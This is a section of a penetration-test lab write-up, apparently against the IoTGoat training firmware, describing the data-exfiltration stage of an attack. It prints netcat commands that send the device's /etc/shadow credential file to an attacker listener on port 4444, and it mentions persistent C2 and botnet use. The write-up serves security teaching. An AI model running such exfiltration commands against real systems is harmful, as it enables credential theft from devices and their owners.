# 7. Actions on Objectives — Data Exfiltration

For the final stage I achieved the objective: stealing data from the device.

## Exfiltrating the credential store

Using the root C2 channel, I sent the device's `/etc/shadow` file across the
network to a netcat listener waiting on Kali on port **4444**, so the stolen
credential file physically left the device and landed on the attacker.

```bash
# on Kali
nc -lvnp 4444 > stolen_shadow.txt

# on the device, over the C2 channel
nc 192.168.1.50 4444 < /etc/shadow
```

![The command used on the device to send its shadow file](../evidence/14-exfil-command.png)

![The stolen shadow file arriving on the Kali attacker machine](../evidence/15-exfil-received.png)

## Impact

Because I had already recovered the `iotgoatuser` credential offline during
weaponisation, the exfiltration and cracking together demonstrate the full
impact: complete theft of the device's credential store, from a device fully
under root control with a reboot-persistent channel. From here the device is
positioned for botnet use — directed to scan, relay, or attack other hosts.

**ATT&CK:** T1005 Data from Local System · T1048 Exfiltration Over Alternative
Protocol.
